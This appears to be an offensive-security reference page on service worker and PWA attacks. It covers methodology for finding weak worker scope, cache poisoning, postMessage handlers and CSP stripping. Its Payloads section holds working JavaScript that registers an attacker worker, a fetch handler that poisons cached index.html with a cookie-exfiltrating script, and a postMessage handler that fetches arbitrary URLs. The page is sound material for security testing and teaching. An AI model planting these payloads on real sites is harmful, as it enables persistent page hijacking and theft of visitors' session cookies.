# Service Worker / PWA Attacks

> Malicious or attacker-influenced service workers that hijack requests, persist cache poisoning across sessions, bypass CSP, confuse scope, or lack integrity/versioning controls.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
    * [Locate the Worker and Scope](#locate-the-worker-and-scope)
    * [Assess Registration Gating](#assess-registration-gating)
    * [Test Cache Poisoning](#test-cache-poisoning)
    * [Audit the postMessage Handler](#audit-the-postmessage-handler)
    * [Check Header/CSP Stripping](#check-headercsp-stripping)
    * [Versioning / Stale Cache](#versioning--stale-cache)
* [Payloads](#payloads)
* [Labs](#labs)
* [References](#references)

## Tools

* [Browser DevTools - Application > Service Workers / Cache Storage](https://developer.chrome.com/docs/devtools/progressive-web-apps/) - Inspect registration scope, caches, message handlers
* [curl](https://curl.se) - Fetch `sw.js` and `manifest.json`

## Methodology

### Locate the Worker and Scope

Fetch `navigator.serviceWorker` registration info; read `sw.js`. Note scope, fetch strategy (cache-first vs network-first — cache-first is the poisoning target), and what it caches (HTML, API responses, scripts).

### Assess Registration Gating

Can ANY page on the origin register a worker? An XSS on the origin (even a sibling path) lets the attacker `navigator.serviceWorker.register('/sw-attack.js')` — the worker persists and intercepts all future navigation, turning subpath XSS into full-origin control.

### Test Cache Poisoning

If cache-first, capture cached HTML, then check whether an attacker-supplied variant (query param in the cache key, or poisoned upstream response) gets served to other users.

### Audit the postMessage Handler

Worker `self.addEventListener('message', ...)` doing `fetch(url)`, `caches.open().put()`, or `postMessage` back with data can enable SSRF-from-browser, cache wipe/poison, or data leaks.

### Check Header/CSP Stripping

Does the worker's fetch handler re-wrap responses such that CSP, X-Frame-Options, COOP are dropped? A cached response missing CSP lets stored XSS fire elsewhere.

### Versioning / Stale Cache

Old cache keys never deleted + new worker versions still reading them = stale malicious content persists.

## Payloads

```js
// Attacker-controlled registration (requires JS on the origin)
navigator.serviceWorker.register('/sw-attack.js', {scope: '/'});

// Malicious worker: poison the cache for all visitors
self.addEventListener('fetch', (event) => {
  event.respondWith(
    caches.open('poison').then(async (cache) => {
      const response = await fetch(event.request);
      if (event.request.url.includes('/index.html')) {
        const poisoned = new Response('<script>exfil(document.cookie)</script>', response);
        cache.put('/index.html', poisoned);
        return poisoned;
      }
      return response;
    })
  );
});

// postMessage abuse: trigger arbitrary fetch from a page
self.addEventListener('message', (event) => {
  fetch(event.data.url).then(r => r.text()).then(t => event.source.postMessage(t));
});
```

```bash
# Inspect the worker + scope
curl -s https://target.com/sw.js
curl -s https://target.com/manifest.json
# then in the browser: registration.scope, caches.keys()
```

## Labs

* [PortSwigger - Web Application labs](https://portswigger.net/web-security/all-labs)
* [TryHackMe - PWA / client-side rooms](https://tryhackme.com)

## References

* [MDN - Service Worker API](https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API)
* [PortSwigger Research - Service worker attacks](https://portswigger.net/research)
